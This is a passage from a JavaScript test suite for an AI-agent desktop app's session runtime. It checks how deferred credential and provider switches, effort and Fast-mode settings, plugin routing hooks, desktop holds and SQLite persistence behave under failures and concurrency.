      assert.deepEqual(read(), old);
      assert.deepEqual([events('failed').length, events('applied').length], [0, 0]);
      return;
    }
    if (mixed) {
      await settleUntil(() => r.row(id).effort === 'low', 'SQLite wrote a mixed row before rejecting the statement');
      assert.equal(getSessionProvider(id), 'prov-a', 'a mixed row cannot publish the candidate');
      r.views.current = [];
      await r.selection.onTurnSettled(id);
      assert.equal(r.selection.hasPendingCredentialSwitch(id), true);
      assert.deepEqual([events('failed').length, events('applied').length], [0, 0]);
      assert.ok(!r.h.events.slice(patchStart).some(e => e.patch?.agentSwitchIntent === null));
      assert.equal(r.userRows(id).length, 1, 'the queued input is still gated');
      r.selection.disposeTurnSettlements();
      assert.equal(r.selection.hasPendingCredentialSwitch(id), false, 'runtime disposal clears its private registration');
      assert.equal(r.row(id).provider_id, 'prov-b', 'disposal leaves the disk outcome intact');
      return;
    }
    if (sqliteCode) {
      await settleUntil(() => faults.includes(sqliteCode), `SQLite itself throws ${sqliteCode}`);
      await r.selection.onTurnSettled(id);
      if (!denyReadback) assert.equal(events('failed').length, 1, JSON.stringify({ logs, settings: read(), faults }));
    }
    if (denyReadback) {
      await settleUntil(() => faults.includes('readback unavailable'), 'the authoritative settings read fails');
      await r.selection.onTurnSettled(id);
      assert.equal(r.selection.hasPendingCredentialSwitch(id), true, 'without a readback the queue must stay gated');
      assert.equal(r.userRows(id).length, 1);
      assert.deepEqual([events('failed').length, events('applied').length], [0, 0]);
      denyReadback = false;
      await r.selection.onTurnSettled(id);
    }
    if (rollback || sqliteCode || readbackUnavailable || boundary === 'close failure' || boundary === 'no available route') {
      await settleUntil(() => events('failed').length > 0, 'the deferred failure is published');
      assert.equal(r.selection.hasPendingCredentialSwitch(id), false, 'the queue gate was already released when notified');
      assert.equal(r.selection.projectIntent(id), null);
      assert.deepEqual(read(), beforeSettlement);
      assert.equal(getSessionProvider(id), 'prov-a');
      const retained = !boundary.startsWith('split') && !boundary.startsWith('another window');
      assert.deepEqual(events('failed').map(e => e.payload),
        [{ sessionId: id, reason: 'apply-failed', ...(retained ? { previousSettingsRetained: true } : {}) }]);
      const patches = r.h.events.slice(patchStart).filter(e => e.type === 'session_changed' && e.sessionId === id &&
        e.patch?.agentSwitchIntent === null);
      assert.equal(patches.length, 1, 'one authoritative patch clears the intent and restores the four fields');
      assert.deepEqual(Object.fromEntries(Object.keys(beforeSettlement).map(key => [key, patches[0].patch[key]])), beforeSettlement);
      assert.equal(events('applied').length, 0);
      await settleUntil(() => r.h.maker.getSession(id)?.sent.includes('followup'), 'the queued input discovers the current route');
      const after = r.h.maker.getSession(id);
      assert.equal(after.sent.filter(text => text === 'followup').length, 1);
      assert.equal(after.model, beforeSettlement.model);
      assert.equal(after.options.providerId, beforeSettlement.providerId);
      if (after !== live) {
        assert.equal(after.options.effort, beforeSettlement.effort);
        assert.equal(after.options.fastMode, beforeSettlement.fastMode);
      }
      await r.selection.onTurnSettled(id);
      assert.equal(events('failed').length, 1, 'a later settlement tick cannot retry this failure');
      return;
    }
    await settleUntil(() => !r.selection.hasPendingCredentialSwitch(id), 'the latest credential choice settles after verified commit');
    const provider = boundary === 'newer choice' ? 'prov-c' : boundary === 'reroute' ? null : 'prov-b';
    const effort = boundary === 'late effort success' || !explicit ? 'high' : 'medium';
    const fastMode = boundary !== 'late Fast success' && !defaults;
    assert.deepEqual(read(), { model: 'small', providerId: provider, effort, fastMode });
    assert.equal(getSessionProvider(id), provider);
    assert.deepEqual(events('applied').map(e => e.payload.providerId), [provider]);
    assert.equal(r.selection.projectIntent(id), null);
    await settleUntil(() => r.h.maker.getSession(id)?.sent.includes('followup'), 'the first input after commit runs');
    const first = r.h.maker.getSession(id);
    assert.deepEqual(first.sent, ['followup']);
    assert.deepEqual([first.model, first.options.providerId, first.options.effort, first.options.fastMode],
      ['small', provider, effort, fastMode]);
  });
}

for (const [name, { effortWrites = [], fastWrites = [], unsupported = null, effort, fastMode = false }] of [
  ['same effort', { effortWrites: ['high'], effort: 'high', fastMode: true }],
  ['changed effort then restored', { effortWrites: ['medium', 'high'], effort: 'high', fastMode: true }],
  ['effort no longer supported', { effortWrites: ['low'], unsupported: 'effort', effort: 'low' }],
  ['no late write', { effort: 'medium', fastMode: true }],
  ['Fast enabled', { fastWrites: [true], effort: 'medium', fastMode: true }],
  ['Fast restored to off', { fastWrites: [true, false], effort: 'medium' }],
  ['Fast no longer supported', { fastWrites: [true], unsupported: 'fastMode', effort: 'high', fastMode: true }],
]) {
  test(`deferred credential fallback preserves committed Host axes: ${name}`, async t => {
    const agent = 'codex';
    const r = await modelChangeRuntime(t, { agent });
    const id = 'deferred-credential-fallback';
    const model = id => ({
      ...switchModel(id), efforts: ['low', 'medium', 'high'], defaultEffort: 'medium', supportsFastMode: true,
    });
    const original = { ...switchViews(agent)[0], models: { [agent]: [model('big')] } };
    const target = { ...original, id: 'prov-b', models: { [agent]: [model('small')] } };
    r.views.current = [original, target];
    await r.createTask(id);
    await r.selection.setEffort(id, 'high');
    await enqueue(r.h, id, { clientId: 'work', text: 'work' });
    const live = r.h.maker.getSession(id);
    live.requiresModelSwitchRebuild = async () => true;
    assert.equal((await r.selection.setModel(id, 'small', 'prov-b', undefined,
      { effort: 'medium', fastMode: true })).pendingUntilSend, true);
    const isRunning = live.isTurnRunning.bind(live);
    let checks = 0;
    live.isTurnRunning = () => ++checks === 1 ? false : isRunning();
    try {
      await assert.rejects(r.selection.applyPendingAgentSwitch(id), CredentialModeSwitchBusyError);
    } finally {
      live.isTurnRunning = isRunning;
    }
    assert.equal(r.selection.hasPendingCredentialSwitch(id), true);
    assert.deepEqual([r.row(id).model, r.row(id).provider_id], ['big', 'prov-a']);

    for (const saved of effortWrites) await r.selection.setEffort(id, saved);
    for (const saved of fastWrites) await r.selection.setFastMode(id, saved);
    const settings = () => {
      const row = r.row(id);
      return [row.model, row.provider_id, row.effort, row.fast_mode === 1];
    };
    assert.deepEqual(settings(), ['big', 'prov-a', effortWrites.at(-1) ?? 'high', fastWrites.at(-1) ?? false]);
    await r.h.queue.enqueue(id, { clientId: 'followup', text: 'followup' });
    assert.deepEqual(live.sent, ['work']);

    r.views.current = [{
      ...original,
      models: { [agent]: [{
        ...model('big'),
        ...(unsupported === 'effort' ? { efforts: ['medium'] } : {}),
        ...(unsupported === 'fastMode' ? { supportsFastMode: false } : {}),
      }] },
    }, { ...target, models: { [agent]: [{ ...model('small'), disabled: true }] } }];
    const eventStart = r.h.events.length;
    live.emit({ type: 'done', data: {}, sessionTurnGeneration: live.generation, sessionInstanceId: live.instanceId });
    const events = kind => r.h.events.slice(eventStart).filter(
      event => event.channel === `maker:session-credential-switch-${kind}` && event.payload.sessionId === id,
    );
    await settleUntil(() => events('applied').length + events('failed').length > 0, 'Host settlement completed');
    assert.deepEqual(settings(), ['big', 'prov-a', effort, fastMode], 'SQLite preserves the committed axes');
    assert.deepEqual([events('applied').length, events('failed').length], unsupported ? [0, 1] : [1, 0]);
    assert.equal(r.selection.hasPendingCredentialSwitch(id), false);
    assert.equal(r.selection.projectIntent(id), null);
    if (unsupported) {
      assert.deepEqual(events('failed')[0].payload, { sessionId: id, reason: 'apply-failed' });
      return;
    }
    assert.deepEqual([getSessionProvider(id), getSessionEffort(id), getSessionFastMode(id)], ['prov-a', effort, fastMode]);
    await settleUntil(() => r.h.maker.getSession(id)?.sent.includes('followup'), 'the queued input dispatches');
    const first = r.h.maker.getSession(id);
    assert.deepEqual([first.model, first.options.providerId, first.options.effort, first.options.fastMode], settings());
    assert.deepEqual(first.sent.filter(text => text === 'followup'), ['followup']);
  });
}

function holdEnginePermissionAck(live) {
  const started = Promise.withResolvers();
  const ack = Promise.withResolvers();
  const native = new Session({
    id: live.id, agentKind: live.agentKind, workDir: live.workDir, permissionMode: 'ask', turnStallMs: 0,
    capabilities: { permissionModes: [{ id: 'ask' }, { id: 'auto' }], setPermissionModeMidSession: { supported: true } },
    handle: { setInteractionResolver() {}, isTurnRunning: () => live.running,
      setPermissionMode() { started.resolve(); return ack.promise; } },
    logger: { child() { return this; }, info() {}, debug() {}, warn() {}, error() {} },
  });
  live.setPermissionMode = mode => native.setPermissionMode(mode);
  live.isTurnRunning = () => native.isTurnRunning();
  return { started: started.promise, release: ack.resolve };
}

async function acceptedPiFallback(t, id, queue = {}) {
  const { r, interrupt, resumed, advanceUntil } = await interruptedFallbackTask(t, id, 'pi', queue);
  const first = r.h.maker.getSession(id);
  await interrupt(first);
  const live = await resumed(first, 2);
  const ack = holdEnginePermissionAck(live);
  const edit = r.selection.setPermissionMode(id, 'auto');
  try {
    await ack.started;
    await interrupt(live);
    await advanceUntil(() => getSessionRuntimeControlSnapshot(id).pending?.profile.providerId === 'prov-b',
      'the second automatic fallback accepted the sibling provider as runtimePending');
  } finally {
    ack.release();
    await edit;
  }
  return { r, resume: () => resumed(live, 3) };
}

function attachRuntimeHookFixture(r, hooks, answer, manifest = {}) {
  const plugin = { manifest: { id: 'router', name: 'Router', version: '1.0.0',
    subscribe: { hooks }, ...manifest }, enabled: true, dir: path.join(r.db.root, 'router'),
    approval: { state: 'approved', revision: 'fixture' } };
  const pluginId = installedGhostStoragePart(plugin);
  const pluginHost = createRuntimePluginHost({
    availableGhosts: () => [plugin], listGhostNotificationCandidates: async () => [plugin],
    findGhostNotificationTarget: key => key === pluginId ? plugin : null,
    findGhostForInstanceId: () => plugin,
    getGhostRuntime: () => ({ stateOf: () => 'running' }),
    broadcastGhostWindowPush() {}, log: { ...quiet, debug() {} },
    getGhostOwnerPushStamp: () => undefined, isGhostOwnerStampCurrent: () => true,
    ghostOwnerScope: { capture: () => 'test', isCurrent: () => true, isStable: () => true },
    modelRouteSources: () => ({ localViews: async () => r.views.current, localAgents: () => ['pi', 'claude-code'] }),
    sendToGhostLogic(key, event) {
      queueMicrotask(() => {
        const verdict = answer(event);
        if (verdict) pluginHost.getGhostSubscriptionGateway().handleVerdict(key, {
          type: 'event-verdict', hookId: event.hookId, ...verdict,
        });
      });
      return true;
    },
  });
  const taskPlugins = createHostTaskRuntimePlugins({ getMaker: () => r.h.maker, pluginHost,
    selection: r.selection, publish: event => r.h.events.push(event), log: quiet });
  return { taskPlugins, pluginId };
}

for (const onFailure of ['allow', 'block']) {
  test(`plugin route at Pi acknowledgement: ${onFailure} leaves one consistent route across hold and release`, async t => {
    const id = `plugin-hold-${onFailure}`;
    let taskPlugins, pluginId;
    const r = await modelChangeRuntime(t, { agent: 'pi', queue: { getTaskRuntimePlugins: () => taskPlugins } });
    providePiWindows(r);
    r.views.current = ['prov-a', 'prov-b'].map(provider => ({ ...switchViews('pi')[0], id: provider }));
    ({ taskPlugins, pluginId } = attachRuntimeHookFixture(r, ['will-start-turn'], () => ({
      action: 'route', route: { agentKind: 'pi', providerId: 'prov-b', model: 'big' },
    })));
    await r.createTask(id);
    const first = await r.runTurn(id, 'initial', { contextTokens: 100, contextWindow: 200_000 });
    await settleUntil(() => !r.h.queue.isTurnRunning(id), 'initial Pi turn ended');
    await writeRuntimePluginSettings(id, { 'will-start-turn': [{ pluginId, onFailure }] });
    const changes = () => r.db.db.prepare('SELECT total_changes() AS count').get().count;
    const closed = [];
    const closeSessionIfCurrent = r.h.maker.closeSessionIfCurrent.bind(r.h.maker);
    r.h.maker.closeSessionIfCurrent = async (...args) => {
      const before = changes();
      await closeSessionIfCurrent(...args);
      r.selection.onSessionClosed(id, args[0]);
      closed.push({ instance: args[0], writes: changes() - before });
    };
    const setModel = first.setModel.bind(first);
    first.setModel = async (...args) => {
      await setModel(...args);
      r.h.queue.holdForDesktop(HELD);
    };
    const eventStart = r.h.events.length;
    await r.h.queue.enqueue(id, { clientId: 'second', text: 'second' });
    await settleUntil(() => onFailure === 'allow'
      ? r.h.maker.getSession(id)?.sent.includes('second')
      : Boolean(r.h.queue.projection(id).error), 'held input was sent or blocked');
    assert.equal(closed.length, 1, 'the original instance retired exactly once');
    assert.equal(closed[0].instance, first);
    assert.equal(closed[0].writes, 0, 'close did not touch the shared SQLite database');
    assert.equal(r.row(id).provider_id, 'prov-a');
    assert.equal(getSessionProvider(id), 'prov-a');
    assert.deepEqual(first.sent, ['work initial']);
    const events = r.h.events.slice(eventStart);
    assert.equal(events.some(event => event.type === 'session_changed' &&
      (event.patch?.providerId === 'prov-b' || event.patch?.runtimeEffective?.providerId === 'prov-b')), false);
    assert.equal(events.some(event => event.channel === 'maker:session-credential-switch-applied'), false);
    const live = r.h.maker.getSession(id);
    if (onFailure === 'allow') {
      assert.equal(live.options.providerId, 'prov-a');
      live.emit({ type: 'done', data: {}, sessionTurnGeneration: live.generation, sessionInstanceId: live.instanceId });
      await settleUntil(() => !r.h.queue.isTurnRunning(id), 'allowed input settled');
    } else {
      assert.equal(live, null);
      assert.match(JSON.stringify(r.h.queue.projection(id).error), /selected runtime plugin stopped/i);
    }
    assert.equal(await r.h.queue.releaseDesktopHold(), true);
    await writeRuntimePluginSettings(id, {});
    if (r.h.maker.getSession(id)) await r.h.maker.closeSession(id);
    await enqueue(r.h, id, { clientId: 'after-hold', text: 'after' });
    assert.equal(r.h.maker.getSession(id).options.providerId, 'prov-a');
  });
}

test('a plugin route refused after an account change leaves the new owner route alone', async t => {
  const id = 'route-owner-changed';
  const r = await modelChangeRuntime(t, { agent: 'pi' });
  t.after(bindHostSessionRuntimeHooks(r.selection));
  providePiWindows(r);
  r.views.current = ['prov-a', 'prov-b'].map(provider => ({ ...switchViews('pi')[0], id: provider }));
  await r.createTask(id);
  const live = await r.runTurn(id, 'initial', { contextTokens: 100, contextWindow: 200_000 });
  const setModel = live.setModel.bind(live);
  live.setModel = async (...args) => {
    await setModel(...args);
    configureHostOwner({ userDataDir: path.join(r.db.root, 'profile'), ownerId: 'other-route-owner' });
    assert.equal(getSessionProvider(id), null, 'the committed boundary already cleared the outgoing cache');
    setSessionProvider(id, 'new-account');
  };
  await assert.rejects(r.selection.applyPluginRoute(id, { agentKind: 'pi', model: 'big', providerId: 'prov-b' }, () => {}, () => {}));
  assert.equal(r.h.maker.getSession(id), null);
  assert.equal(getSessionProvider(id), 'new-account');
  assert.equal(r.row(id).provider_id, 'prov-a');
});

test('a plugin route waiting for the task lock cannot retire the next owner’s instance', async t => {
  const id = 'route-owner-changed-under-lock';
  const r = await modelChangeRuntime(t, { agent: 'pi' });
  t.after(bindHostSessionRuntimeHooks(r.selection));
  providePiWindows(r);
  r.views.current = ['prov-a', 'prov-b'].map(provider => ({ ...switchViews('pi')[0], id: provider }));
  await r.createTask(id);
  const old = await r.runTurn(id, 'initial', { contextTokens: 100, contextWindow: 200_000 });
  const lock = await holdSendLock(id);
  const held = sendToSessionLocks.get(id);
  const update = assert.rejects(r.selection.applyPluginRoute(id, {
    agentKind: 'pi', model: 'big', providerId: 'prov-b',
  }, () => {}, () => {}));
  let next;
  try {
    await settleUntil(() => sendToSessionLocks.get(id) !== held, 'the route is queued behind the task lock');
    configureHostOwner({ userDataDir: path.join(r.db.root, 'profile'), ownerId: 'other-owner-under-lock' });
    await r.h.maker.closeSession(id);
    next = await r.h.maker.createSession({ ...old.options, providerId: 'next-owner' });
    setSessionProvider(id, 'next-owner');
  } finally {
    await lock.release();
    await update;
  }
  assert.equal(r.h.maker.getSession(id), next);
  assert.equal(getSessionProvider(id), 'next-owner');
  assert.equal(r.row(id).provider_id, 'prov-a');
});

test('a cold plugin route retires the Pi instance that window verification opened', async t => {
  let taskPlugins;
  const id = 'cold-hook-rejected';
  const r = await modelChangeRuntime(t, { agent: 'pi', queue: { getTaskRuntimePlugins: () => taskPlugins } });
  providePiWindows(r);
  r.views.current = ['prov-a', 'prov-b'].map(provider => ({ ...switchViews('pi')[0], id: provider }));
  await r.createTask(id);
  await r.runTurn(id, 'initial', { contextTokens: 100, contextWindow: 200_000 });
  await settle();
  await r.h.maker.closeSession(id);
  forgetSessionLastLiveUsage(id);
  let rejectedInstance;
  const create = r.h.maker.createSession.bind(r.h.maker);
  r.h.maker.createSession = async opts => {
    const live = await create(opts);
    if (!rejectedInstance) {
      rejectedInstance = live;
      const setModel = live.setModel.bind(live);
      live.setModel = async (...args) => {
        await setModel(...args);
        r.h.queue.holdForDesktop(HELD);
      };
    }
    return live;
  };
  const { taskPlugins: hooks, pluginId } = attachRuntimeHookFixture(r, ['will-start-turn'], () => ({
    action: 'route', route: { agentKind: 'pi', providerId: 'prov-b', model: 'big' },
  }));
  taskPlugins = hooks;
  await writeRuntimePluginSettings(id, { 'will-start-turn': [{ pluginId, onFailure: 'allow' }] });
  await enqueue(r.h, id, { clientId: 'cold', text: 'cold' });
  assert.equal(r.h.queue.isHeldForDesktop(), true, 'Pi changed before the hold');
  assert.ok(rejectedInstance);
  assert.notEqual(r.h.maker.getSession(id), rejectedInstance);
  assert.equal(rejectedInstance.sent.length, 0);
  assert.equal(r.h.maker.getSession(id).options.providerId, 'prov-a');
  assert.equal(getSessionProvider(id), 'prov-a');
  assert.equal(r.row(id).provider_id, 'prov-a');
});

test('a plugin route commits and sends through the selected Pi provider without a hold', async t => {
  const id = 'plugin-route-unheld';
  let taskPlugins;
  const r = await modelChangeRuntime(t, { agent: 'pi', queue: { getTaskRuntimePlugins: () => taskPlugins } });
  providePiWindows(r);
  r.views.current = ['prov-a', 'prov-b'].map(provider => ({ ...switchViews('pi')[0], id: provider }));
  await r.createTask(id);
  const live = await r.runTurn(id, 'initial', { contextTokens: 100, contextWindow: 200_000 });
  await settleUntil(() => !r.h.queue.isTurnRunning(id), 'initial Pi turn ended');
  const { taskPlugins: hooks, pluginId } = attachRuntimeHookFixture(r, ['will-start-turn'], () => ({
    action: 'route', route: { agentKind: 'pi', providerId: 'prov-b', model: 'big' },
  }));
  taskPlugins = hooks;
  await writeRuntimePluginSettings(id, { 'will-start-turn': [{ pluginId, onFailure: 'block' }] });
  await enqueueUntilSent(r.h, id, { clientId: 'route', text: 'route' }, 2);
  assert.equal(r.h.maker.getSession(id), live);
  assert.equal(live.options.providerId, 'prov-b');
  assert.equal(getSessionProvider(id), 'prov-b');
  assert.equal(r.row(id).provider_id, 'prov-b');
});

for (const timing of ['before-replay', 'during-verdict']) {
  test(`plugin overflow replay: ${timing} follows onFailure=block without changing the stored route`, async t => {
    const id = `plugin-replay-${timing}`;
    let taskPlugins;
    const r = await modelChangeRuntime(t, { agent: 'pi', queue: { getTaskRuntimePlugins: () => taskPlugins } });
    providePiWindows(r);
    r.views.current = ['prov-a', 'prov-b'].map(provider => ({ ...switchViews('pi')[0], id: provider }));
    await r.createTask(id);
    await enqueue(r.h, id, { clientId: 'original', text: 'work' });
    const live = r.h.maker.getSession(id);
    const { taskPlugins: hooks, pluginId } = attachRuntimeHookFixture(r, ['will-start-turn'], () => {
      if (timing === 'during-verdict') r.h.queue.holdForDesktop(HELD);
      return { action: 'route', route: { agentKind: 'pi', providerId: 'prov-b', model: 'big' } };
    });
    taskPlugins = hooks;
    await writeRuntimePluginSettings(id, { 'will-start-turn': [{ pluginId, onFailure: 'block' }] });
    if (timing === 'before-replay') r.h.queue.holdForDesktop(HELD);
    live.emit({ type: 'error', data: OVERFLOW, sessionTurnGeneration: live.generation, sessionInstanceId: live.instanceId });
    await settleUntil(() => r.db.errorRows(id).length ||
      (r.h.maker.getSession(id) !== live && r.h.maker.getSession(id)?.sent.length), 'replay recovered or failed');
    assert.equal(r.h.maker.getSession(id), null);
    assert.equal(r.db.errorRows(id).length, 1);
    assert.equal(r.row(id).provider_id, 'prov-a');
  });
}

test('task runtime plugins apply the selected prompt and contextual note on a cold queued send', async t => {
  let taskPlugins;
  const r = await modelChangeRuntime(t, { queue: { getTaskRuntimePlugins: () => taskPlugins } });
  const { taskPlugins: hooks, pluginId } = attachRuntimeHookFixture(r, ['will-compose-context'],
    () => ({ action: 'context', blocks: [{ id: 'note', text: 'Fixture reference text' }] }),
    { systemPrompt: [{ id: 'prompt', order: 0, text: 'Fixture task prompt' }] });
  taskPlugins = hooks;
  const id = 'plugin-prompt-context';
  await r.createTask(id);
  await writeRuntimePluginSettings(id, { 'system-prompt': [{ pluginId, onFailure: 'block' }],
    'will-compose-context': [{ pluginId, onFailure: 'block' }] });
  const prefs = ownerScopedPath('runtime-plugin-prefs.json');
  const saved = readFileSync(prefs);
  await enqueue(r.h, id, { clientId: 'note', text: 'work' });
  const session = r.h.maker.getSession(id);
  assert.match(session.options.userPrompt, /Fixture task prompt/);
  assert.doesNotMatch(session.options.userPrompt, /Fixture reference text/);
  assert.match(JSON.stringify(session.sent), /Fixture reference text/);
  assert.deepEqual(readFileSync(prefs), saved, 'applying the stored selection leaves its bytes untouched');
});

for (const action of ['block', 'rewrite']) {
  test(`plugin user message: ${action} applies before storage and reaches the client`, async t => {
    let taskPlugins;
    const r = await modelChangeRuntime(t, { queue: { getTaskRuntimePlugins: () => taskPlugins } });
    const id = `plugin-message-${action}`;
    const { taskPlugins: hooks } = attachRuntimeHookFixture(r, ['will-user-message'],
      () => action === 'block' ? { action, reason: 'fixture block' } : { action, text: 'approved replacement' });
    taskPlugins = hooks;
    await r.createTask(id);
    await r.h.queue.enqueue(id, { clientId: 'message', text: 'unreviewed input' });
    await settleUntil(() => (action === 'rewrite' && r.h.maker.getSession(id)?.sent.length) ||
      r.h.events.some(e => e.channel === 'ghosts:user-message-blocked'), 'plugin decision became visible');
    const rows = r.userRows(id).map(row => row.content);
    if (action === 'block') {
      assert.deepEqual(rows, []);
      assert.equal(r.h.maker.getSession(id), null);
    } else {
      assert.match(rows.join(' '), /approved replacement/);
      assert.doesNotMatch(rows.join(' '), /unreviewed input/);
      assert.match(JSON.stringify(r.h.maker.getSession(id).sent), /approved replacement/);
    }
    assert.equal(r.h.events.filter(event => event.channel === (action === 'block'
      ? 'ghosts:user-message-blocked' : 'ghosts:user-message-rewritten')).length, 1);
  });
}

test('deferred Pi settlement clears the rejected route on release after a desktop edit', async t => {
  const id = 'deferred-pi-held-ack';
  const r = await modelChangeRuntime(t, { agent: 'pi' });
  providePiWindows(r);
  r.views.current = ['prov-a', 'prov-b', 'prov-c'].map(provider => ({ ...switchViews('pi')[0], id: provider }));
  await r.createTask(id);
  await enqueue(r.h, id, { clientId: 'first', text: 'work' });
  const live = r.h.maker.getSession(id);
  acceptSessionRuntimeMutation({ sessionId: id, source: 'fallback', deferred: true,
    profile: { agentKind: 'pi', model: 'big', providerId: 'prov-b', effort: null, fastMode: false } });
  const setModel = live.setModel.bind(live);
  live.setModel = async (...args) => {
    await setModel(...args);
    r.h.queue.holdForDesktop(HELD);
  };
  live.emit({ type: 'done', data: {}, sessionTurnGeneration: live.generation, sessionInstanceId: live.instanceId });
  await settleUntil(() => r.h.queue.isHeldForDesktop(), 'hold arrived during Pi acknowledgement');
  await settle();
  assert.equal(r.h.maker.getSession(id), live);
  assert.equal(getSessionProvider(id), 'prov-b');
  assert.equal(r.row(id).provider_id, 'prov-a');
  assert.equal(getSessionRuntimeControlSnapshot(id).pending?.profile.providerId, 'prov-b');
  r.db.db.prepare('UPDATE sessions SET provider_id = ? WHERE id = ?').run('prov-c', id);
  assert.equal(await r.h.queue.releaseDesktopHold(), true);
  assert.equal(getSessionRuntimeControlSnapshot(id).pending, null);
  assert.equal(r.h.maker.getSession(id), null);
  assert.equal(getSessionProvider(id), null, 'release clears the old in-memory route before normal sends resume');
  assert.equal(runtimeCancellations(r, id).surfaced, 1);
  await enqueue(r.h, id, { clientId: 'next', text: 'next' });
  assert.equal(r.h.maker.getSession(id).options.providerId, 'prov-c');
  assert.equal(r.row(id).provider_id, 'prov-c');
});

test('plugin settings refused under the write lock preserve the file and emit no patch', async t => {
  const r = await modelChangeRuntime(t);
  const id = 'locked-runtime-prefs';
  await r.createTask(id);
  const previous = { 'will-start-turn': [{ pluginId: 'fixture', onFailure: 'block' }] };
  await writeRuntimePluginSettings(id, previous);
  const prefs = ownerScopedPath('runtime-plugin-prefs.json');
  const bytes = readFileSync(prefs);
  const entered = Promise.withResolvers();
  const events = [];
  const settings = createHostRuntimePluginSettings({
    maker: r.h.maker, selection: r.selection, publish: event => events.push(event),
    profileHold: () => r.h.queue.isHeldForDesktop() ? HELD : null,
    holdGeneration: r.h.queue.profileHoldGeneration,
    resolveGhostControlPointPlugin: (_point, pluginId) => { entered.resolve(); return pluginId; },
  });
  let result;
  await withCrossProcessLock(prefs + '.lock', { label: 'fixture-holder', waitMs: 1000 }, async lease => {
    assert.equal(lease.held, true);
    result = settings(id, { 'will-start-turn': [{ pluginId: 'fixture', onFailure: 'allow' }] });
    void result.catch(() => {});
    await entered.promise;
    await settle();
    r.h.queue.holdForDesktop(HELD);
    assert.equal(await r.h.queue.releaseDesktopHold(), true, 'even a hold that ends invalidates this admission');
  });
  await assert.rejects(result, /HOST_PROFILE_IN_USE_BY_DESKTOP/);
  assert.deepEqual(readFileSync(prefs), bytes);
  assert.deepEqual(events, []);
  assert.deepEqual(await settings(id), previous);
});

test('assembled task plugin preferences follow the live queue through failed release and retry', async t => {
  const r = await modelChangeRuntime(t);
  const id = 'release-runtime-prefs';
  await r.createTask(id);
  const previous = { 'will-start-turn': [{ pluginId: 'fixture', onFailure: 'block' }] };
  const next = { 'will-start-turn': [{ pluginId: 'fixture', onFailure: 'allow' }] };
  await writeRuntimePluginSettings(id, previous);
  const prefs = ownerScopedPath('runtime-plugin-prefs.json');
  const before = readFileSync(prefs);
  const fixture = profileReleaseFixture(t);
  const events = [];
  const settings = bindHostProfileServices(fixture.queue).plugins({ maker: r.h.maker, selection: r.selection,
    resolveGhostControlPointPlugin: (_point, pluginId) => pluginId, publish: event => events.push(event) });
  await fixture.occupy(HELD);
  await assert.rejects(settings(id, next), { code: 'PRECONDITION_FAILED', message: '[PRECONDITION_FAILED] ' + HELD });
  await fixture.failRelease();
  await assert.rejects(settings(id, next), { code: 'PRECONDITION_FAILED', reason: 'HOST_PROFILE_RELEASE_FAILED' });
  assert.deepEqual(readFileSync(prefs), before);
  assert.deepEqual(events, []);
  await fixture.recover();
  await settings(id, next);
  assert.deepEqual(await settings(id), next);
  assert.equal(events.length, 1);
});

for (const withdraw of [false, true]) {
  test(`auto-resume route switch: a deferred Pi fallback ${withdraw ? 'reports cancellation if the source disappears' : 'runs the subsequent turn on the accepted source'}`, async t => {
    const id = withdraw ? 'fb-pi-cancel' : 'fb-pi-apply';
    const { r, resume } = await acceptedPiFallback(t, id);
    const control = () => getSessionRuntimeControlSnapshot(id);
    assert.equal(control().pending.source, 'fallback');
    if (withdraw) r.views.current = r.views.current.filter(view => view.id !== 'prov-b');
    const continuation = await resume();
    continuation.emit({ type: 'done', data: {}, sessionTurnGeneration: continuation.generation, sessionInstanceId: continuation.instanceId });
    await settleUntil(() => !r.h.queue.isTurnRunning(id), 'the continued turn ended');
    await settle();
    await r.h.maker.closeSession(id);
    await enqueue(r.h, id, { clientId: 'next-input', text: 'next' });
    const nextRoute = r.h.maker.getSession(id).options;
    assert.deepEqual({ pending: control().pending?.profile.providerId ?? null, next: nextRoute.providerId, ...runtimeCancellations(r, id) },
      { pending: null, next: withdraw ? 'prov-a' : 'prov-b', history: withdraw ? 1 : 0, surfaced: withdraw ? 1 : 0 });
  });
}

for (const operation of ['picker', 'rename', 'budget']) {
  test(`runtime control producer: Pi ${operation} overlapping a permission acknowledgement`, async t => {
    const id = 'control-' + operation;
    const r = await modelChangeRuntime(t, { agent: 'pi' });
    providePiWindows(r);
    await r.createTask(id);
    await enqueue(r.h, id, { clientId: 'original', text: 'work' });
    const live = r.h.maker.getSession(id);
    const ack = holdEnginePermissionAck(live);
    t.after(() => { appliedContextWindowBudgets.delete(id); pendingSessionContextWindowBudgetReconciles.delete(id); });
    if (operation === 'budget') await taskListUpdate(r)(id, { contextWindowBudget: 100_000 });
    if (operation === 'picker') assert.equal((await r.selection.setModel(id, 'small', undefined, undefined, undefined)).pendingUntilSend, true);
    if (operation === 'rename') r.rename('big', 'xai/big');
    assert.equal(getSessionRuntimeControlSnapshot(id).pending, null);
    const entered = Promise.withResolvers();
    const listing = Promise.withResolvers();
    const interceptList = () => {
      r.views.beforeList = () => {
        delete r.views.beforeList;
        entered.resolve();
        return listing.promise;
      };
    };
    if (operation === 'budget') interceptList();
    live.emit({ type: 'done', data: {}, sessionTurnGeneration: live.generation, sessionInstanceId: live.instanceId });
    await settleUntil(() => !r.h.queue.isTurnRunning(id), 'the original turn ended');
    if (operation !== 'budget') {
      interceptList();
      await r.h.queue.enqueue(id, { clientId: 'next', text: 'next input' });
    }
    await entered.promise;
    const edit = r.selection.setPermissionMode(id, 'auto');
    try {
      await ack.started;
      listing.resolve();
      await settle();
      const pending = getSessionRuntimeControlSnapshot(id).pending;
      assert.deepEqual({ source: pending?.source, model: pending?.profile.model }, {
        source: 'agent', model: operation === 'picker' ? 'small' : operation === 'rename' ? 'xai/big' : 'big',
      });
    } finally {
      listing.resolve(); ack.release(); await edit;
    }
    if (operation === 'budget') {
      await r.h.queue.enqueue(id, { clientId: 'next', text: 'next input' });
    } else {
      await settleUntil(() => r.h.queue.projection(id).recovery?.kind === 'queue-head', 'the route change deferred before send');
      await r.h.queue.retryLastError(id);
    }
    await settleUntil(() => r.h.maker.getSession(id)?.sent.includes('next input'), 'the first input after the edit reached the engine');
    const next = r.h.maker.getSession(id);
    next.emit({ type: 'done', data: {}, sessionTurnGeneration: next.generation, sessionInstanceId: next.instanceId });
    await settleUntil(() => !r.h.queue.isTurnRunning(id), 'the next turn ended');
    await settle();
    await r.h.queue.enqueue(id, { clientId: 'following', text: 'following input' });
    await settleUntil(() => r.h.maker.getSession(id)?.sent.includes('following input'), 'the following turn reached its runtime');
    assert.deepEqual({ pending: getSessionRuntimeControlSnapshot(id).pending?.profile.model ?? null,
      nextModel: r.h.maker.getSession(id).model, ...runtimeCancellations(r, id) },
